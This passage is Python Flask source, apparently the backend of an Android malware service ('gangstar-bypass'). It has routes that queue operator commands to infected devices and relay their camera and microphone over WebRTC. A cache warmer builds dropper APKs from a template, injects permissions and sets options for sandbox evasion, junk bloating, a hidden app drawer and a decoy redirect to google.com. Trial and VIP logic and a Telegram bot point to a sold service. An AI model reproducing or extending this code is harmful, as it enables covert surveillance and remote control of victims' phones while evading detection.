        DEVICE_SESSIONS[device_id]["commands"] = []
        
    return jsonify({"success": True, "commands": cmds})


@app.route('/remote/disconnect', methods=['POST'])
def remote_disconnect():
    data = request.json or {}
    device_id = data.get('device_id')
    if device_id:
        with DEVICE_SESSIONS_LOCK:
            DEVICE_SESSIONS.pop(device_id, None)
        print(f"[WebRTC] Dispositivo desconectado: {device_id}")
    return jsonify({"success": True})


@app.route('/remote/devices', methods=['GET'])
def remote_devices_list():
    if 'username' not in session:
        return jsonify({"success": False, "message": "Login requerido"}), 401
    
    username = session['username']
    role = session.get('role', 'operator')
    
    online_devices = []
    now = datetime.now()
    with DEVICE_SESSIONS_LOCK:
        for dev_id, dev in DEVICE_SESSIONS.items():
            if role in ('owner', 'admin') or dev.get("owner_username") == username:
                last_seen = dev.get("last_seen")
                is_online = last_seen and (now - last_seen).total_seconds() <= 30
                if is_online:
                    online_devices.append({
                        "device_id": dev_id,
                        "owner_username": dev.get("owner_username"),
                        "last_seen": last_seen.isoformat(),
                        "has_offer": dev.get("offer") is not None,
                        "has_answer": dev.get("answer") is not None
                    })
    return jsonify(online_devices)


@app.route('/remote/signal/offer', methods=['POST'])
def remote_signal_offer():
    if 'username' not in session:
        return jsonify({"success": False, "message": "Login requerido"}), 401
    data = request.json or {}
    device_id = data.get('device_id')
    sdp = data.get('sdp')
    stream_type = data.get('type', 'camera')
    
    if not device_id or not sdp:
        return jsonify({"success": False, "message": "Dados incompletos"}), 400
        
    with DEVICE_SESSIONS_LOCK:
        if device_id in DEVICE_SESSIONS:
            DEVICE_SESSIONS[device_id]["offer"] = {"sdp": sdp, "type": stream_type}
            DEVICE_SESSIONS[device_id]["answer"] = None
            DEVICE_SESSIONS[device_id]["device_candidates"] = []
            DEVICE_SESSIONS[device_id]["viewer_candidates"] = []
            return jsonify({"success": True})
        else:
            return jsonify({"success": False, "message": "Dispositivo offline"}), 404


@app.route('/remote/signal/offer-pending', methods=['GET'])
def remote_signal_offer_pending():
    device_id = request.args.get('device_id')
    if not device_id:
        return jsonify({"success": False, "message": "Falta device_id"}), 400
        
    with DEVICE_SESSIONS_LOCK:
        if device_id in DEVICE_SESSIONS and DEVICE_SESSIONS[device_id]["offer"]:
            offer = DEVICE_SESSIONS[device_id]["offer"]
            DEVICE_SESSIONS[device_id]["offer"] = None
            return jsonify({"success": True, "offer": offer})
            
    return jsonify({"success": False})


@app.route('/remote/signal/answer', methods=['POST'])
def remote_signal_answer():
    data = request.json or {}
    device_id = data.get('device_id')
    sdp = data.get('sdp')
    
    if not device_id or not sdp:
        return jsonify({"success": False, "message": "Dados incompletos"}), 400
        
    with DEVICE_SESSIONS_LOCK:
        if device_id in DEVICE_SESSIONS:
            DEVICE_SESSIONS[device_id]["answer"] = {"sdp": sdp}
            return jsonify({"success": True})
            
    return jsonify({"success": False, "message": "Dispositivo offline"}), 404


@app.route('/remote/signal/answer-pending', methods=['GET'])
def remote_signal_answer_pending():
    if 'username' not in session:
        return jsonify({"success": False, "message": "Login requerido"}), 401
    device_id = request.args.get('device_id')
    if not device_id:
        return jsonify({"success": False, "message": "Falta device_id"}), 400
        
    with DEVICE_SESSIONS_LOCK:
        if device_id in DEVICE_SESSIONS and DEVICE_SESSIONS[device_id]["answer"]:
            answer = DEVICE_SESSIONS[device_id]["answer"]
            DEVICE_SESSIONS[device_id]["answer"] = None
            return jsonify({"success": True, "answer": answer})
            
    return jsonify({"success": False})


@app.route('/remote/signal/ice', methods=['POST'])
def remote_signal_ice():
    if 'username' not in session:
        return jsonify({"success": False, "message": "Login requerido"}), 401
    data = request.json or {}
    device_id = data.get('device_id')
    candidate = data.get('candidate')
    
    if not device_id or not candidate:
        return jsonify({"success": False, "message": "Dados incompletos"}), 400
        
    with DEVICE_SESSIONS_LOCK:
        if device_id in DEVICE_SESSIONS:
            DEVICE_SESSIONS[device_id]["viewer_candidates"].append(candidate)
            return jsonify({"success": True})
            
    return jsonify({"success": False, "message": "Dispositivo offline"}), 404


@app.route('/remote/signal/ice-pending', methods=['GET'])
def remote_signal_ice_pending():
    if 'username' not in session:
        return jsonify({"success": False, "message": "Login requerido"}), 401
    device_id = request.args.get('device_id')
    if not device_id:
        return jsonify({"success": False, "message": "Falta device_id"}), 400
        
    with DEVICE_SESSIONS_LOCK:
        if device_id in DEVICE_SESSIONS:
            candidates = DEVICE_SESSIONS[device_id]["device_candidates"]
            DEVICE_SESSIONS[device_id]["device_candidates"] = []
            return jsonify({"success": True, "candidates": candidates})
            
    return jsonify({"success": False})


@app.route('/remote/signal/ice-device', methods=['POST'])
def remote_signal_ice_device():
    data = request.json or {}
    device_id = data.get('device_id')
    candidate = data.get('candidate')
    
    if not device_id or not candidate:
        return jsonify({"success": False, "message": "Dados incompletos"}), 400
        
    with DEVICE_SESSIONS_LOCK:
        if device_id in DEVICE_SESSIONS:
            DEVICE_SESSIONS[device_id]["device_candidates"].append(candidate)
            return jsonify({"success": True})
            
    return jsonify({"success": False, "message": "Dispositivo offline"}), 404


@app.route('/remote/signal/ice-viewer-pending', methods=['GET'])
def remote_signal_ice_viewer_pending():
    device_id = request.args.get('device_id')
    if not device_id:
        return jsonify({"success": False, "message": "Falta device_id"}), 400
        
    with DEVICE_SESSIONS_LOCK:
        if device_id in DEVICE_SESSIONS:
            candidates = DEVICE_SESSIONS[device_id]["viewer_candidates"]
            DEVICE_SESSIONS[device_id]["viewer_candidates"] = []
            return jsonify({"success": True, "candidates": candidates})
            
    return jsonify({"success": False})


@app.route('/remote/command', methods=['POST'])
def remote_command():
    if 'username' not in session:
        return jsonify({"success": False, "message": "Login requerido"}), 401
    data = request.json or {}
    device_id = data.get('device_id')
    cmd = data.get('command')
    
    if not device_id or not cmd:
        return jsonify({"success": False, "message": "Dados incompletos"}), 400
        
    with DEVICE_SESSIONS_LOCK:
        if device_id in DEVICE_SESSIONS:
            DEVICE_SESSIONS[device_id]["commands"].append(cmd)
            print(f"[WebRTC] Comando '{cmd}' enfileirado para {device_id}")
            return jsonify({"success": True})
            
    return jsonify({"success": False, "message": "Dispositivo offline"}), 404


@app.route('/remote/view', methods=['GET'])
def remote_view():
    if 'username' not in session:
        return redirect(url_for('login'))
    return redirect('/painel?tab=remote')




def _warm_one(permission, redirect_url=""):
    """Aquecimento do cache estrutural para uma combinacao
    permission_type x redirect_url (o build forca vpn p/ nao-VIP e o
    painel costuma usar https://google.com/ — sem essas variantes, todo
    build real perdia o cache e recompilava 2 min no 0.1 CPU)."""
    try:
        # request.host_url chega http (LB termina TLS) — warm usa o mesmo prefixo
        # senao a chave estrutural nunca bate com a do build real
        host = os.environ.get('GANGSTAR_PUBLIC_URL', 'http://byp8088--gangstar-bypass--klnb722fkwmx.code.run')
        # Mesma normalizacao do build real (normalize_interface_config):
        # struct duplicado a mao divergia do painel (webrtc True vs False)
        # e a chave do warm nunca batia com a do 1o build
        _raw_warm = {"permission_type": permission, "interface_style": "default",
                     "hide_drawer": False, "sandbox_evasion": False, "junk_bloating": False,
                     "webrtc_enabled": False, "webrtc_camera": False, "webrtc_microphone": False,
                     "redirect_url": redirect_url, "title_size": "24"}
        _cfg_warm = normalize_interface_config(json.dumps(_raw_warm), "App")
        struct = {k: _cfg_warm.get(k) for k in (
            "permission_type", "interface_style", "hide_drawer", "sandbox_evasion",
            "junk_bloating", "redirect_url", "title_size")}
        struct["webrtc_enabled"] = bool(_cfg_warm.get("webrtc_enabled", False))
        struct["webrtc_camera"] = bool(_cfg_warm.get("webrtc_camera", False))
        struct["webrtc_microphone"] = bool(_cfg_warm.get("webrtc_microphone", False))
        try:
            _h = hashlib.sha256()
            for _root, _dirs, _files in os.walk(DROPPER_TEMPLATE):
                _dirs[:] = [d for d in _dirs if d != 'build']
                for _fn in sorted(_files):
                    _fp = os.path.join(_root, _fn)
                    try:
                        with open(_fp, 'rb') as _fh:
                            _h.update(os.path.relpath(_fp, DROPPER_TEMPLATE).encode())
                            while True:
                                _chunk = _fh.read(65536)
                                if not _chunk:
                                    break
                                _h.update(_chunk)
                    except Exception:
                        pass
            tpl_sig = _h.hexdigest()[:12]
        except Exception:
            tpl_sig = 'notpl'
        key_src = json.dumps({"cfg": struct, "host": host, "user": "admin",
                              "icon": "noicon", "tpl": tpl_sig}, sort_keys=True, ensure_ascii=False)
        key = hashlib.sha256(key_src.encode()).hexdigest()[:16]
        print(f"[warm] {permission} chave={key} src={key_src}")
        cache_dir = os.path.join(app.config['UPLOAD_FOLDER'], '.dropper_cache')
        cached = os.path.join(cache_dir, f"{key}_unsigned.apk")
        if os.path.exists(cached):
            print(f"[warm] cache {key} ja existe")
            return
        work = os.path.join(app.config['UPLOAD_FOLDER'], f".warm_{key}")
        if os.path.isdir(work):
            shutil.rmtree(work, ignore_errors=True)
        shutil.copytree(DROPPER_TEMPLATE, work)
        try:
            from permission_injector import apply_permission_configuration
            apply_permission_configuration(work, permission)
        except Exception as e:
            print(f"[warm] permission battery: {e}")
        try:
            with open(os.path.join(work, "assets/server_config.json"), 'w', encoding='utf-8') as f:
                json.dump({"server_url": host, "owner_username": "admin", "enabled": True,
                           "heartbeat_interval": 10, "webrtc_camera": False,
                           "webrtc_microphone": False}, f, indent=2)
        except Exception:
            pass
        os.makedirs(cache_dir, exist_ok=True)
        # nice -n 19: o warm nao pode sufocar o Flask/probe no 0.1 CPU
        # (4 combos sequenciais davam ~15 min de 503s e varredura de build)
        cmd = f'nice -n 19 "{JAVA_BIN}" -Xmx64m -XX:MetaspaceSize=16m -XX:MaxMetaspaceSize=32m -XX:+UseSerialGC -Xss256k -Dfile.encoding=utf-8 -jar "{APKTOOL_JAR}" b "{work}" -o "{cached}"'
        res = subprocess.run(cmd, shell=True, capture_output=True, text=True, stdin=subprocess.DEVNULL, timeout=420)
        if os.path.exists(cached):
            print(f"[warm] cache {key} aquecido (rc={res.returncode})")
        else:
            print(f"[warm] cache {key} falhou: {(res.stderr or '')[:160]}")
        shutil.rmtree(work, ignore_errors=True)
    except Exception as e:
        print(f"[warm] {e}")


def _warm_dropper_cache():
    """Aquecimento do cache estrutural apos o boot. 0.1 CPU: espera 45s e
    pula se um build real ja entrou (evita subir 2a JVM em cima dele).
    Aquece battery e vpn: o build real forca vpn p/ nao-VIP e a chave
    difere da de battery, entao uma unica chave deixava o 1o build lento."""
    time.sleep(45)
    if any(isinstance(v, dict) and v.get("progress", 100) < 100 and not v.get("error") for v in BUILD_STATUS.values()):
        print("[warm] build em andamento, adiando warm para o proximo boot")
        return
    # So os 2 do vpn: o build real do painel e quase sempre vpn +
    # https://google.com/ (e vpn sem redirect). 4 combos sequenciais no
    # 0.1 CPU davam ~15 min de JVM pesada, o Flask respondia 503 e um
    # build iniciado na janela era varrido como "instancia reiniciou".
    # Battery fica pra o 1o build compilar e cachear (600s + fallback).
    # Se um build real entrar no meio, para de aquecer o resto.
    for _perm, _redir in (("vpn", "https://google.com/"), ("vpn", "")):
        if any(isinstance(v, dict) and v.get("progress", 100) < 100 and not v.get("error") for v in BUILD_STATUS.values()):
            print("[warm] build real entrou, parando o aquecimento")
            break
        _warm_one(_perm, _redir)


if __name__ == '__main__':
    _sweep_stale_builds()
    threading.Thread(target=_warm_dropper_cache, daemon=True).start()
    start_telegram_bot_polling()
    start_expired_trials_cleanup_thread()
    # Tenta rodar no IP específico (0.0.0.0) na porta 8088 conforme solicitado pelo usuário.
    # Se o IP ou a porta estiverem indisponíveis localmente, usa 0.0.0.0 (todos os IPs) na porta 8088,
    # e caso a porta 8088 necessite de privilégios adicionais, retorna para a porta 8088.
    import sys
    try:
        print("Tentando iniciar no IP 0.0.0.0 na porta 8088...")
        sys.stdout.flush()
        app.run(debug=False, host='0.0.0.0', port=8088, threaded=True, processes=1)
    except BaseException as e:
        print(f"Erro ao ligar no IP 0.0.0.0 na porta 80: {e}")
        print("Tentando iniciar no IP 0.0.0.0 (todas as interfaces) na porta 8088...")
        sys.stdout.flush()
        try:
            app.run(debug=False, host='0.0.0.0', port=8088, threaded=True, processes=1)
        except BaseException as e2:
            print(f"Erro ao ligar na porta 8088: {e2}")
            print("Iniciando no IP 0.0.0.0 na porta padrão 5000...")
            sys.stdout.flush()
            app.run(debug=False, host='0.0.0.0', port=8088, threaded=True, processes=1)